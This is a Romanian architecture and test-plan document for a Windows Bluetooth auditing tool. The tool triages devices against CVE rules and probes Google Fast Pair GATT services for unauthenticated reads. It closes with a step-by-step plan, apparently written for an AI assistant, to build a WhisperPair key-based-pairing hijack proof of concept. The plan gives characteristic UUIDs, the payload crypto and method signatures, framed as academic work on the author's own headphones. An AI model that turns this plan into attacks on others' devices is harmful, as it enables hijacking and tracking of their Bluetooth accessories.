# Fluxul aplicației (BluetoothAuditor)

## 1. Etapele de execuție (Pipeline)

1. **Verificare dispozitive conectate la gazdă (`ConnectedDeviceChecker`)**
   - Interoghează Windows (`DeviceInformation`) cu `GetDeviceSelectorFromPairingState(true)` pentru Bluetooth Classic (BR/EDR) și BLE, filtrează după proprietatea `System.Devices.Aep.IsConnected`, elimină duplicatele Dual-Mode după `DeviceId` și curăță prefixul artefact `LE-` din nume prin `Utils/NameHelper.CleanDeviceName`.
   - *Exemplu observat (hardware personal de test):* `[Classic] Philips TAT3509` cu adresa publică `18:9C:2C:E2:AD:64`.

2. **Încărcare baze de date & istoric (în paralel)**
   - `master_oui.txt` — baza IEEE/Wireshark (~40.765 / ~59.320 prefixe) pentru identificarea producătorului din adresele MAC publice.
   - `company_identifiers.yaml` — registrul oficial Bluetooth SIG (4.071 companii) pentru decodarea *Company ID*-urilor din pachetele BLE.
   - `vulnerabilities.json` — catalogul extern de reguli (9 reguli, incluzând `WHISPERPAIR-GFPS` / `CVE-2025-36911` cu suport pentru `FastPair_ModelID:` și keyword-ul `Philips`) folosit atât de motorul de triaj `ReconEngine`, cât și de `ActiveGattProber` pentru alegerea serviciilor sondate.
   - `devices_db.json` — istoricul persistent al dispozitivelor observate anterior. La încărcare, numele vechi cu prefix `LE-` sunt migrate prin `NameHelper.CleanDeviceName`, iar ingestia pasivă aplică aceeași curățare înainte de salvare.

3. **Detecție pasivă & filtrare (`BleAdvertisementScanner` / `PassiveDetectionService`)**
   - Ascultă pachetele BLE Advertising folosind `BluetoothLEAdvertisementWatcher` (fără a iniția conexiuni către dispozitivele țintă).
   - Clasifică adresa MAC (`ClassifyAddress`): păstrează doar adresele stabile (`Public` și `Random-Static`) și ignoră adresele rotative efemere (`RPA` / `NRPA`) care își schimbă valoarea periodic, prevenind poluarea bazei de date.
   - Extrage MAC, nume, RSSI, `CompanyIds`, `ServiceUuids` și, pentru pachetele *Service Data — 16-bit UUID* (`DataType == 0x16`) cu UUID `0xFE2C` (Google Fast Pair) de cel puțin 5 octeți, extrage **Model ID-ul pe 3 octeți (little-endian)** sub forma `FastPair_ModelID:0xXXXXXX`. Actualizează `devices_db.json`.

4. **Triaj pasiv (`ReconEngine`) & export candidați (`recon_targets.json`)**
   - Evaluează dispozitivele selectate (toate din sesiune/istoric sau cele filtrate prin `--connect=<filtru>`) față de regulile din `vulnerabilities.json`.
   - Recunoaște semnalul specific `FastPair_ModelID:` ca semnal puternic (`strongSignal = true`) și îl include în raport, dar nu îl tratează drept confirmare. Încrederea devine `Probabil` când există și un semnal slab corelat (`strongSignal && weakSignal`, ex. Company ID / vendor) sau firmware confirmat; pentru regula `WHISPERPAIR-GFPS`, încrederea urcă la `Probabil` doar după confirmarea activă (`Security.FastPairUnauthenticatedReadConfirmed == true`). Altfel rămâne la nivelul `Candidat` din catalog. Afișează raportul în consolă și salvează candidații în `recon_targets.json`.
   - Când rulează împreună cu `--active-scan`, `Program` execută un **al doilea triaj** după sondare, ca `recon_targets.json` să reflecte `GattAccess` și flagul de confirmare actualizate în aceeași sesiune.

5. **Scanare activă / Sondare GATT (`--active-scan`) — integrată**
   - Modulul `ActiveGattProber.ProbeAsync` deschide conexiuni BLE (`BluetoothLEDevice`), enumeră serviciile GATT (cu retry pe `GetGattServicesAsync`: max. 3 încercări, pauză de 2 secunde), citește *Device Information Service (`0x180A`)* și *Generic Access (`0x1800`)* și, doar pentru serviciile care se potrivesc cu `signals.serviceUuidPrefixes` dintr-o regulă (`ReconEngine.FindRuleForServiceUuid`, ex. `0xFE2C` / `WHISPERPAIR-GFPS` sau Airoha RACE), testează **citirea neautentificată** (`ReadValueAsync`) pe caracteristicile cu proprietatea `Read`, fără a forța pairing/bonding sau scrieri distructive.
   - Fiecare încercare este păstrată în `Security.UnauthenticatedReads` (`GattReadEvidence`: serviciu, caracteristică, regulă, status, valoare text/hex sau protecție). Dacă citirea reușește pe un dispozitiv neîmperecheat (`!record.Security.IsPaired`), valoarea citită devine dovada vizibilă în raport (`Vulnerabilitate Confirmată`, `Fail`), se adaugă o notă `CRITIC` în `AuditNotes` și, pentru regula `WHISPERPAIR-GFPS`, se setează `Security.FastPairUnauthenticatedReadConfirmed = true`. Dacă serverul răspunde cu `InsufficientEncryption` / `InsufficientAuthentication`, raportul marchează `Negativ/Protejat` (`Pass`), fără fals-pozitiv.
   - Sondarea rulează cu `timeoutSeconds: 15` și `maxRetries: 3` pentru conectare (pauză de 3 secunde între încercări); enumerarea serviciilor are propriul retry (3 încercări, pauză de 2 secunde), astfel încât `Unreachable` să nu mai apară imediat după o conectare reușită. În consolă sunt afișate condițiile necesare rezultatelor corecte: ținta nu trebuie să fie conectată la laptop sau la telefon, trebuie să fie în rază (RSSI ideal > -70 dBm) și în mod discoverable dacă e cazul.
   - După sondare, `Program` salvează `devices_db.json` și, dacă `--connect` este activ, rulează al doilea triaj `ReconEngine` pe aceleași obiecte deja actualizate.
   - Atenție: această etapă **nu mai este pasivă** — deschide conexiune BLE către țintă.

---

## 2. Arhitectura aplicației — Ce face fiecare clasă

### Orchestrare și nivel de intrare
* **`Program`** (`Program.cs`): Punctul de intrare al aplicației (`Main`, `Task<int>`). Parsează argumentele din linia de comandă prin `ScanOptions.Parse`, care returnează un `ParseResult` cu opțiuni și erori; argumentele invalide sunt afișate la `stderr`, urmate de help, iar procesul iese cu codul `1` (fără `Environment.Exit` în parser). Coordonează ordinea etapelor: verificare dispozitive conectate $\rightarrow$ scanare pasivă $\rightarrow$ filtrare $\rightarrow$ triaj `ReconEngine` $\rightarrow$ sondare activă opțională (`ActiveGattProber`, prin `--active-scan`) $\rightarrow$ salvare rezultate $\rightarrow$ al doilea triaj când `--connect` și `--active-scan` rulează împreună.
* **`ConnectedDeviceChecker`**: Verifică ce dispozitive Bluetooth (Classic / BR/EDR și BLE) sunt deja conectate la laptop în momentul pornirii aplicației. Folosește selectoare separate pentru dispozitive împerecheate, citește `System.Devices.Aep.IsConnected`, elimină duplicatele Dual-Mode după același `DeviceId` și elimină prefixul `LE-` din numele afișat prin `NameHelper` (`ConnectedDeviceInfo(Name, Id, Transport)`).

### Achiziție de date și persistență
* **`PassiveDetectionService`**: Motorul de scanare pasivă BLE. Pornește `BluetoothLEAdvertisementWatcher` pe durata configurată, interceptează pachetele *Advertising* și *Scan Response*, parsează secțiunile `0x16` (inclusiv `FastPair_ModelID:0xXXXXXX` pentru `0xFE2C`), filtrează adresele rotative temporare și actualizează înregistrările stabile în baza de date.
* **`DeviceHistoryStore`**: Gestionează citirea și scrierea fișierului `devices_db.json`. Încarcă istoricul la pornire (`LoadAsync`), aplică observațiile pasive (`ApplyPassiveObservations`), salvează modificările în format JSON (`SaveAsync`) și generează notele pasive (`BuildPassiveNotes`). Înregistrările noi primesc `Security.Transport = BluetoothTransport.BleAdvertising`, iar cele vechi, fără câmpul `Transport`, sunt migrate la aceeași valoare la încărcare. Numele sunt curățate centralizat prin `NameHelper.CleanDeviceName` atât la ingestie, cât și la migrarea istoricului vechi (prefixul `LE-`).

### Utilitare de identificare și rezolvare
* **`PassiveDetectionService.ClassifyAddress`**: Normalizează adresele MAC (12 caractere hexazecimale fără separatori) și determină tipul adresei BLE analizând biții primului octet:
  - `Public` — adresă fixă alocată de producător;
  - `Random-Static` — adresă random fixă pe durata ciclului de alimentare (primii 2 biți sunt `11`, ex. `0xD1`);
  - `Random-Resolvable(RPA)` / `Random-NonResolvable` — adrese temporare rotative, ignorate la salvare dacă nu există deja în istoric.
* **`PassiveLookupStore`**: Încarcă `master_oui.txt` și identifică producătorul hardware după prefixul OUI al adresei MAC; dacă adresa este de tip `Random-*`, returnează explicit `"N/A (adresa random - OUI nu se aplica)"` pentru a evita identificări false. De asemenea, încarcă `company_identifiers.yaml` și traduce *Company ID*-urile din pachetele BLE în numele oficial al companiei (ex. `0x00E0` $\rightarrow$ `Google`, `0x01DD` $\rightarrow$ `Koninklijke Philips N.V.`).
* **`NameHelper`** (`Utils/NameHelper.cs`): Helper centralizat pentru normalizarea numelor. Elimină prefixul `LE-` adăugat de Windows pentru dispozitivele Dual-Mode și returnează `(fara nume)` pentru șiruri goale. Este folosit de `ConnectedDeviceChecker`, `DeviceHistoryStore` și `ActiveGattProber`, ca numele să fie consecvent în consolă, în `devices_db.json` și în raportul de triaj.

### Analiză de securitate (Triaj pasiv & Sondare activă)
* **`ReconEngine`**: Motorul de analiză pasivă. Încarcă regulile din `vulnerabilities.json`, verifică dacă un dispozitiv expune semnale asociate unor CVE-uri cunoscute (UUID-uri de servicii, `FastPair_ModelID:`, Company ID-uri, tipare de nume sau versiuni) și generează lista de ținte candidate în `recon_targets.json`. Model ID-ul rămâne semnal puternic pentru triaj, dar pentru `WHISPERPAIR-GFPS` încrederea urcă la `Probabil` doar când `Security.FastPairUnauthenticatedReadConfirmed` este `true` (dovadă activă), nu pe baza valorii Model ID. Prin `FindRuleForServiceUuid`, aceleași reguli decid și ce servicii GATT sunt sondate prin citire neautentificată.
  - **`VulnerabilityRule` / `RuleSignals`**: Modelele care descriu o regulă din `vulnerabilities.json` și condițiile ei de potrivire.
  - **`BluetoothTarget` / `VulnerabilityHypothesis`**: Modelele rezultatului de triaj pentru un dispozitiv și ipoteza de vulnerabilitate (ex. `CVE-2025-36911` / WhisperPair), incluzând încrederea și pașii activi necesari pentru confirmare.
* **`ActiveGattProber`**: Modulul de sondare activă GATT (pentru `--active-scan`), responsabil de conectarea la țintele BLE conectabile (retry/timeout), enumerarea serviciilor GATT (retry separat pe `GetGattServicesAsync`), extragerea metadatelor hardware/firmware din *Device Information Service (`0x180A`)*, curățarea numelui GATT prin `NameHelper` și testarea citirii neautentificate pe caracteristicile `Read` ale serviciilor selectate de regulile din `vulnerabilities.json`. La succes pe un dispozitiv neîmperecheat salvează valoarea citită în `UnauthenticatedReads` și setează flagul folosit de al doilea triaj.

### Modele de date (`BluetoothDeviceRecord` și sub-componentele sale)
* **`BluetoothDeviceRecord`**: Entitatea centrală salvată în `devices_db.json`, care agregă identitatea de bază (`MacAddress`, `Name`, `Vendor`), metadatele de timp (`FirstSeen`, `LastConnected`, `ConnectionCount`, `LastScanMode`) și sub-obiectele de mai jos:
* **`PassiveChipsetInfo`**: Date despre controller-ul Bluetooth / Link Manager Protocol (`LmpManufacturerId`, `LmpManufacturerName`, `LmpVersion`, `LmpSubversion`) și identificatorii PnP / Device ID (`DeviceIdSource`, `DeviceIdVendorId`, `DeviceIdVendorName`, `DeviceIdProductId`).
* **`PassiveHardwareInfo`**: Identificatori hardware Windows (`HardwareIds`) și informații citite activ prin GATT DIS (`GattManufacturerName`, `HardwareRevision`, `FirmwareRevision`).
* **`PassiveSecurityInfo`**: Postura de securitate și conectivitate. Câmpul tipizat `Transport` (`BluetoothTransport.Unknown` / `BleAdvertising` / `BleConnected` / `BrEdrClassic`) înlocuiește șirul liber anterior; `ConnectionType` este proprietatea derivată afișată în consolă și JSON. Restul câmpurilor: `IsPaired`, `ProtectionLevel`, `GattAccess`, `ExposedServices`, `AuditNotes`, `UnauthenticatedReads` (`GattReadEvidence` — dovezi ale citirilor neautentificate, cu valoare text/hex sau status de protecție) și `FastPairUnauthenticatedReadConfirmed` (setat de sonda activă, citit de `ReconEngine`).
* **`PassiveAdvertisementSnapshot`**: Ultimul instantaneu recepționat în pachetele BLE Advertising (`LastAdvertised`, `LastRssi`, `AddressKind`, `Connectable`, `Companies`, `CompanyIds`, `ServiceUuids`).

---

## 2.1 Structura folderelor (layout)

```text
Lectura/alpha01/
├─ Program.cs                        # Main, orchestrația CLI + al doilea triaj după --active-scan
├─ alpha0.1.csproj                   # proiect .NET 10 windows10.0.19041.0 (WinRT)
├─ alpha0.1.slnx                     # soluția Visual Studio
├─ flux.md                           # documentul unic: arhitectură + cod + așteptări testare
├─ company_identifiers.yaml          # registry Bluetooth SIG (~4071 companii)
├─ master_oui.txt                    # prefixe OUI IEEE/Wireshark
├─ Models/
│  ├─ ScanOptions.cs                 # parsare validată --help/--scan/--no-scan/--connect/--active-scan
│  ├─ BluetoothDeviceRecord.cs       # entitatea persistată + enum BluetoothTransport
│  └─ ConnectedDeviceChecker.cs      # inventar dispozitive conectate (Classic vs BLE)
├─ PassiveDetection/
│  └─ PassiveDetectionService.cs     # watcher BLE, clasificare adresă, FastPair_ModelID
├─ ActiveDetection/
│  └─ ActiveGattProber.cs            # sondare GATT cu retry/timeout + citiri pe serviciile din reguli
├─ Analysis/
│  ├─ ReconEngine.cs                 # triaj pasiv pe reguli
│  └─ vulnerabilities.json           # catalogul de reguli (CVE / CWE)
├─ Data/
│  ├─ DeviceHistoryStore.cs          # citire/scriere devices_db.json + migrare nume LE-
│  └─ PassiveLookupStore.cs          # OUI + Bluetooth SIG
├─ Utils/
│  └─ NameHelper.cs                  # curățare centralizată a prefixului LE-
├─ bin/Debug/net10.0-windows10.0.19041.0/
│  ├─ devices_db.json                # istoricul persistent (generat la rulare)
│  └─ recon_targets.json             # candidații triajului (generat la rulare)
└─ obj/                              # artefacte intermediate de build
```

### Fluxul de date (diagramă Mermaid)

```mermaid
flowchart TD
    A[Program.Main / ScanOptions] --> B[ConnectedDeviceChecker]
    B -->|Classic vs BLE, dedup| C[PassiveDetectionService]
    C -->|advertising + FastPair_ModelID| D[DeviceHistoryStore]
    D -->|devices_db.json| E[ReconEngine]
    R[vulnerabilities.json] --> E
    R -->|serviceUuidPrefixes| H
    E -->|candidați| F[recon_targets.json]
    F --> G{--active-scan?}
    G -->|da| H[ActiveGattProber: conectare 3 retry + servicii 3 retry]
    H -->|GattAccess / AuditNotes / UnauthenticatedReads| D
    H -->|--connect| J[ReconEngine: al doilea triaj]
    J -->|candidați actualizați| F
    G -->|nu| I[Output consolă]
```

### Modelul de date central (diagramă Mermaid UML)

```mermaid
classDiagram
    class BluetoothDeviceRecord {
        +string MacAddress
        +string Name
        +string Vendor
        +PassiveChipsetInfo Chipset
        +PassiveHardwareInfo Hardware
        +PassiveSecurityInfo Security
        +PassiveAdvertisementSnapshot Advertisement
        +string LastScanMode
    }
    class PassiveSecurityInfo {
        +BluetoothTransport Transport
        +string ConnectionType
        +bool IsPaired
        +string GattAccess
        +List~string~ ExposedServices
        +List~string~ AuditNotes
        +List~GattReadEvidence~ UnauthenticatedReads
        +bool FastPairUnauthenticatedReadConfirmed
    }
    class GattReadEvidence {
        +string ServiceUuid
        +string CharacteristicUuid
        +string RuleId
        +string Status
        +bool Protected
        +string Value
        +string ValueHex
    }
    class PassiveAdvertisementSnapshot {
        +DateTime LastAdvertised
        +int LastRssi
        +string AddressKind
        +bool Connectable
        +List~string~ ServiceUuids
    }
    BluetoothDeviceRecord *-- PassiveSecurityInfo
    BluetoothDeviceRecord *-- PassiveAdvertisementSnapshot
```

---

## 3. Exemplu concret de date observate & Flux de testare (Philips TAT3509 — hardware personal)

Testarea se realizează pe căștile personale **Philips TAT3509**, unde același dispozitiv fizic folosește două adrese diferite în funcție de transport:
* **Bluetooth Classic (conectat la laptop):** `18:9C:2C:E2:AD:64` (adresă `Public`, prefix OUI `18:9C:2C`).
* **Bluetooth Low Energy (advertising pasiv):** `D1:D3:2C:E2:AD:64` (adresă `Random-Static`, unde primii 2 octeți sunt înlocuiți cu `D1:D3`, iar ultimii 4 octeți `2C:E2:AD:64` rămân identici cu cei ai adresei Classic).

### Pași de rulare și verificare
1. **Compilare:** Șterge folderele `bin` și `obj` din `alpha01` și rulează `dotnet build`.
2. **Scanare pasivă cu extragere Model ID:**
   ```bash
   dotnet run -- --scan=10 --debug
   ```
   Verifică în `ServiceUuids` prezența `0000fe2c-0000-1000-8000-00805f9b34fb` și `FastPair_ModelID:0xXXXXXX`.
3. **Triaj și sondă activă GATT pe ținta BLE:**
   ```bash
   dotnet run -- --no-scan --connect="D1D32CE2AD64" --active-scan
   ```
   Verifică în consolă testul de citire neautentificată pe `0xFE2C`, actualizarea `AuditNotes` (`CRITIC` / `INFO`) în `devices_db.json` și nivelul de încredere în `recon_targets.json`.

---

## Observații așteptate (înainte de testare, căștile deconectate)

Această secțiune descrie **comportamentul așteptat**, nu un output real. Outputul efectiv se adaugă separat, după rularea testului.

### Cum ar trebui să arate dispozitivul Philips TAT3509 după actualizare

* **Classic (BR/EDR):** adresa publică `18:9C:2C:E2:AD:64`. Când căștile sunt deconectate de laptop, `ConnectedDeviceChecker` **nu** trebuie să le mai afișeze la `[CONECTAT]`. Dacă sunt reconnectate, linia trebuie etichetată `[BR/EDR] Philips TAT3509 (...)` — fără prefixul `LE-`.
* **BLE:** adresa `Random-Static` `D1:D3:2C:E2:AD:64` rămâne detectabilă prin advertising atâta timp cât căștile emit pachete. În `devices_db.json` trebuie să apară cu `Security.Transport = BleAdvertising`, deci `ConnectionType = "BLE (advertising pasiv)"`, nu vechiul text liber `"BLE (doar advertising)"`.
* **Dual-Mode:** același dispozitiv fizic nu trebuie duplicat. Windows poate raporta numele `LE-Philips TAT3509`; `NameHelper.CleanDeviceName` elimină prefixul, iar dedupul după `DeviceId` împiedică apariția a două intrări pentru aceeași legătură.
* **Fast Pair:** în `ServiceUuids` trebuie să apară `0000fe2c-0000-1000-8000-00805f9b34fb` și un `FastPair_ModelID:0xXXXXXX` (cei 3 octeți little-endian din `0x16`). `ReconEngine` marchează semnalul ca puternic, dar încrederea rămâne `Candidat` în triajul pasiv dacă nu există și un semnal slab corelat; `Probabil` cere `strongSignal && weakSignal`, firmware confirmat sau, pentru `WHISPERPAIR-GFPS`, confirmarea activă a citirii neautentificate pe `0xFE2C` (`FastPairUnauthenticatedReadConfirmed`). Valoarea Model ID poate diferi între sesiuni/adrese (`0x1D4000`, `0x804000`, `0x0E4000`, `0x024000` în teste) — de verificat. Valoarea exactă nu trebuie considerată identitate fixă a dispozitivului.

### La rularea `dotnet run -- --no-scan --connect=2CE2AD64 --active-scan`

1. `[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.` — consecința directă a deconectării căștilor.
2. Primul triaj poate raporta candidați `WhisperPair` din istoric (`Service UUID` / `FastPair_ModelID`) și poate include `WEAK-PAIRING-OR-OPEN-GATT` pe baza unei valori vechi `GattAccess = Success`. După sondarea activă, `Program` salvează `GattAccess`/flagul în `devices_db.json` și rulează **al doilea triaj**, care folosește starea proaspătă: dacă `GattAccess` nu mai este `Success`, candidatul `WEAK-PAIRING-OR-OPEN-GATT` dispare; dacă `FastPairUnauthenticatedReadConfirmed` este `true`, `WHISPERPAIR-GFPS` urcă la `Probabil`. Ambele triajuri sunt afișate în consolă, iar `recon_targets.json` este rescris cu rezultatul final.
3. Sondarea activă trebuie să afișeze `Tentativa conectare la ...`, `Tip adresă: Random-Static, Timeout: 15s, Retry: 3`, apoi max. 3 încercări cu mesajul `Așteptare 3 secunde...`. Pentru un dispozitiv oprit/deconectat, rezultatul așteptat este `Acces GATT esuat: Unreachable (după 3 încercări)`. După o conectare reușită, enumerarea serviciilor are propriul retry: `Încercare enumerare servicii 1/3...`, `2/3...`, `3/3...`, cu pauză de 2 secunde; dacă toate eșuează, `GattAccess` primește statusul final (ex. `Unreachable`, `ProtocolError`), iar nota din `AuditNotes` menționează cele 3 încercări. Outputul de mai jos este anterior acestei modificări.
4. Dacă scopul este confirmarea activă a WhisperPair, căștile trebuie puse în mod pairing/discoverable; atunci se așteaptă `-> [!] SUCCES: Citire neautentificata pe caracteristica fe2c...`, nota `CRITIC` în `AuditNotes` (doar când `IsPaired == false`) și `FastPairUnauthenticatedReadConfirmed = true`, care permite celui de-al doilea triaj să afișeze `[Probabil] WhisperPair`.
5. Linia `Transport: BLE (advertising pasiv)` trebuie afișată pentru fiecare țintă sondată. Înregistrările vechi din `devices_db.json` fără `Transport` sunt migrate la `BleAdvertising` la încărcare, deci nu trebuie să apară `Necunoscut` pentru ele.

> Notă: `Unreachable` poate apărea și când dispozitivul este conectat la altă gazdă (telefon), nu numai când este oprit. Deconectarea de pe laptop elimină doar zgomotul din `[CONECTAT]`, nu și advertisingul BLE.

> Stare după test (înainte de modificările Qwen): `[CONECTAT] Nu exista niciun dispozitiv...` s-a confirmat în majoritatea runurilor; `Unreachable` după conectare s-a confirmat pe ținte cu RSSI slab (`Hue Play`, `-91 dBm`); confirmarea activă WhisperPair a reapărut pe `C4022CE2AD64`, inclusiv cu `--no-scan`. WhisperPair a rămas atunci `Candidat`, nu `Probabil`, pentru că triajul nu folosea încă flagul de confirmare activă. Detalii în secțiunea de OUTPUT de mai jos; comportamentul actual este descris în secțiunile de arhitectură și COD.

---

## 4. Plan: de la detecția actuală la dovada WhisperPair (brief pentru Qwen.ai)

### 4.1 Context scurt — ce face aplicația acum
Aplicația `BluetoothAuditor` (alpha01) este un auditor Bluetooth modular pe Windows/WinRT (.NET 10).
*   **Detecție Pasivă:** Scanează advertising BLE, extrage MAC, RSSI, Company IDs și UUID-uri de servicii. Parsează secțiunile `0x16` pentru a identifica serviciul Google Fast Pair (`0xFE2C`) și încearcă extragerea Model ID-ului.
*   **Triaj (ReconEngine):** Corelează semnalele pasive cu reguli din `vulnerabilities.json` (ex. `WHISPERPAIR-GFPS`). Acordă niveluri de încredere (`Candidat`, `Probabil`) bazate pe prezența UUID-urilor, vendor keywords și Model ID.
*   **Detecție Activă (Sondă Non-Invazivă):** La flag-ul `--active-scan`, se conectează GATT la ținte, enumeră serviciile și citește caracteristicile `Read` din serviciul `0xFE2C` fără pairing. Dacă reușește pe un dispozitiv neîmperecheat, setează flagul `FastPairUnauthenticatedReadConfirmed`, ridicând încrederea la `Probabil`.
*   **Limitare Actuală:** Aplicația detectează *susceptibilitatea* (configurare slabă), dar nu execută atacul complet de hijacking (WhisperPair) descris în paper-ul KU Leuven.

### 4.2 Ce avem vs. ce cere paperul (One Tap to Hijack Them All)

Paperul descrie un atac în 7 pași pentru a prelua controlul unui dispozitiv Fast Pair care nu este în mod de pairing. Iată alinierea cu codul nostru actual:

| Pas | Cerință Paper (§4.3 / §5) | Stare Cod Actual | Gap / De Implementat |
| :--- | :--- | :--- | :--- |
| **1** | **Obținere Model ID** (din advertising sau char `FE2C1233`) | Parțial. Extragem din advertising (`0x16`), dar valoarea e instabilă. Citirea din GATT lipsește. | Implementare citire robustă din `FE2C1233` dacă lipsește din adv. |
| **2** | **Cheie Publică Anti-Spoofing** asociată Model ID-ului | **Lipsește.** | Bază de date locală (`fastpair_models.json`) cu cheile publice cunoscute. |
| **3** | **ECDH secp256r1** + derivare cheie sesiune (SHA-256 pe coordonata x → AES-128) | **Lipsește.** | Modul crypto pentru generare pereche efemeră și derivare cheie. |
| **4** | **Payload Criptat** (16 octeți: BLE Addr + Nonce + Flags) cifrat AES-128-ECB | **Lipsește.** | Construcție payload și criptare bloc. |
| **5** | **Scriere Key-based Pairing** pe char `FE2C1234` + activare notificări | **Lipsește.** | Modul de scriere GATT (`WriteValueAsync`) și ascultare răspuns. |
| **6** | **Interpretare Răspuns:** Provider trimite adresa BR/EDR dacă e vulnerabil | **Lipsește.** | Parsing notificare pentru extragerea adresei Classic. |
| **7** | **Attach BR/EDR** + Passkey + Account Key (Find My Device) | **Out of Scope.** | Prea complex/riscant pentru licență. Ne oprim la Pasul 6 ca dovadă. |

**UUID-urile Caracteristicilor Fast Pair (Serviciul `0xFE2C`):**
*   `FE2C1233-8366-4814-8EB0-01DE32100BEA`: **Model ID** (Read)
*   `FE2C1234-8366-4814-8EB0-01DE32100BEA`: **Key-based Pairing** (Write/Notify) ← *Ținta atacului*
*   `FE2C1235-8366-4814-8EB0-01DE32100BEA`: **Passkey** (Read/Notify)
*   `FE2C1236-8366-4814-8EB0-01DE32100BEA`: **Account Key** (Write)

### 4.3 Cum ar arăta codul — Arhitectura Propusă

Nu modificăm `ActiveGattProber.cs` existent (care rămâne non-invaziv). Adăugăm un modul nou, opt-in, sub un flag explicit (ex. `--whisper-poc`).

**Structura Fișierelor Noi (`ActiveDetection/`):**
1.  `FastPairCrypto.cs`: Wrapper peste `System.Security.Cryptography` pentru ECDH P-256, SHA-256 și AES-128-ECB.
2.  `FastPairModelCatalog.cs`: Interfață și implementare JSON pentru maparea Model ID → Cheie Publică Anti-Spoofing.
3.  `KeyBasedPairingProber.cs`: Logica de orchestrare a atacului (conectare, criptare, scriere, așteptare răspuns).

**Schițe de Semnături (C#):**

```csharp
// ActiveDetection/FastPairCrypto.cs
public static class FastPairCrypto
{
    // Generează pereche efemeră secp256r1
    public static (byte[] PrivateKey, byte[] PublicKey) GenerateEphemeralKeyPair();

    // ECDH(priv, providerPub) -> SHA-256(coordonata x) -> primii 16 octeți = Cheie AES
    public static byte[] DeriveSessionKey(byte[] privateKey, byte[] providerPublicKey);

    // Criptare AES-128-ECB (fără padding, exact 16 octeți)
    public static byte[] EncryptBlock(byte[] key, byte[] plaintext);
}

// ActiveDetection/FastPairModelCatalog.cs
public sealed record FastPairModelInfo(string ModelId, byte[] AntiSpoofingPublicKey, string? ProductName);
public interface IFastPairModelCatalog
{
    bool TryGet(string modelIdHex, out FastPairModelInfo info);
}

// ActiveDetection/KeyBasedPairingProber.cs
public sealed record WhisperPairResult(
    bool IsVulnerable,
    string? BrEdrAddressObserved,
    string Evidence);

public static class KeyBasedPairingProber
{
    public static async Task<WhisperPairResult> ExecuteAttackAsync(
        BluetoothDeviceRecord record,
        IFastPairModelCatalog catalog,
        CancellationToken ct);
}
```

**Fluxul `ExecuteAttackAsync`:**
1.  Conectare BLE la `record.MacAddress` (folosind retry-ul existent).
2.  Citire Model ID din char `FE2C1233` (dacă nu e deja cunoscut).
3.  Lookup cheie publică în `catalog`. Dacă nu există → Abort ("Model necunoscut").
4.  Generare chei efemere și derivare cheie sesiune (`FastPairCrypto`).
5.  Construire payload 16 octeți: `[BLE Address (6)] [Nonce (8)] [Flags (2)]`.
6.  Criptare payload cu AES-128-ECB.
7.  Activare notificări pe char `FE2C1234`.
8.  Scriere payload criptat + cheia noastră publică pe `FE2C1234`.
9.  Așteptare notificare (timeout 5s).
10. Dacă vine răspuns → Parsează adresa BR/EDR → `IsVulnerable = true`.

### 4.4 Întrebarea ta despre Connectable

> *"Nuanță importantă din paper: atacul funcționează chiar dacă dispozitivul e conectat la telefon. Filtrul nostru actual `Advertisement.Connectable == true` este prea restrictiv?"*

**Răspuns:** Da, este prea restrictiv pentru un PoC real, dar WinRT are limitări.
*   **Teoretic:** Atacul funcționează în "steady state" (conectat la alt device).
*   **Practic (WinRT):** Dacă dispozitivul e conectat la laptop, WinRT îl ascunde din watcher sau blochează conexiuni concurente. Dacă e conectat la telefon, s-ar putea să nu mai fie "Connectable" în advertising, dar tot răspunde la connection request.
*   **Decizie:** Pentru PoC, vom relaxa filtrul în `KeyBasedPairingProber` să încerce conexiunea la orice dispozitiv cu UUID `0xFE2C`, indiferent de flag-ul `Connectable` din advertising, dar vom afișa un warning dacă dispozitivul pare ocupat.

### 4.5 Windows vs VM Linux — Fezabilitate

| Componentă | Windows / WinRT (.NET) | Linux (BlueZ / Python) | Verdict |
| :--- | :--- | :--- | :--- |
| **Crypto (P-256, AES)** | Nativ în .NET (`System.Security`) | Librării Python (`cryptography`) | **Windows OK** |
| **GATT Read/Write** | API stabil (`GattCharacteristic`) | `gatttool` / `bleak` | **Windows OK** |
| **Notificări GATT** | Suportat (`ValueChanged`) | Suportat | **Windows OK** |
| **Attach BR/EDR** | Dificil (API-uri limitate pentru pairing forțat) | Ușor (`bluetoothctl connect`) | **Linux mai bun** |
| **Sniffing HCI** | Imposibil fără driver special | Ușor (`hcidump`) | **Linux necesar doar pentru debug** |

**Recomandare:** Implementăm Pașii 1–6 pe **Windows** în C#. Este suficient pentru a demonstra vulnerabilitatea ("Providerul a răspuns la cererea de pairing neautorizată"). Pasul 7 (preluarea contului) este riscant și etic dubios, așa că îl lăsăm ca "work future" sau îl simulăm într-un VM Linux separat dacă comisia cere neapărat demonstrarea hijacking-ului complet.

### 4.6 Întrebări deschise ridicate de Qwen.ai

> Qwen.ai a formulat aceste puncte ca întrebări **către noi**, nu ca răspunsuri primite. Le păstrăm aici ca listă de verificare înainte de implementare.

1.  **Cheile Anti-Spoofing:** Unde găsesc o listă validă de Model ID-uri Philips TAT3509 și cheile lor publice asociate? Există un repo GitHub sau trebuie să le extrag manual din APK-ul Android Fast Pair?
2.  **Structura Payload-ului:** Confirmi layout-ul exact al celor 16 octeți pentru `FE2C1234`? (Ordine little-endian pentru adresă? Cum generez nonce-ul corect?)
3.  **WinRT Write Permissions:** Caracteristica `FE2C1234` necesită `WriteWithoutResponse` sau `WriteWithResponse`? WinRT blochează scrierea dacă dispozitivul nu este împerecheat?
4.  **Parsing Răspuns:** Cum arată binar notificarea de răspuns? Trebuie să caut adresa BR/EDR într-un offset specific?
5.  **Philips Patched?** Am făcut un update de firmware recent. Cum pot verifica rapid dacă Model ID-ul meu mai este în lista vulnerabilă înainte de a scrie codul?
6.  **Gestionarea Erorilor:** Dacă scrierea eșuează cu `AccessDenied`, înseamnă că e imun sau că e deja conectat la alt device?
7.  **Etichetare în UI:** Cum distingem în output clar între "Sondă Non-Invazivă" (cea veche) și "Atac WhisperPair" (noua)?

### 4.7 Constrângeri Etice și Tehnice

*   **Ținte:** Exclusiv dispozitivele mele personale (Philips TAT3509, Sony WH-1000XM5 pentru teste negative).
*   **Non-Destructiv:** Fără jamming, fără flood, fără forțarea deconectării de la telefon.
*   **Opt-In:** Modulul de atac nu rulează niciodată default. Necesită flag explicit `--whisper-poc`.
*   **Scop Academic:** Demonstrarea faptului că *predicatul de pairing* nu este verificat corect de firmware, nu exploatarea maliciousă a conturilor Google.

### 4.8 Precizări după integrarea răspunsului Qwen.ai

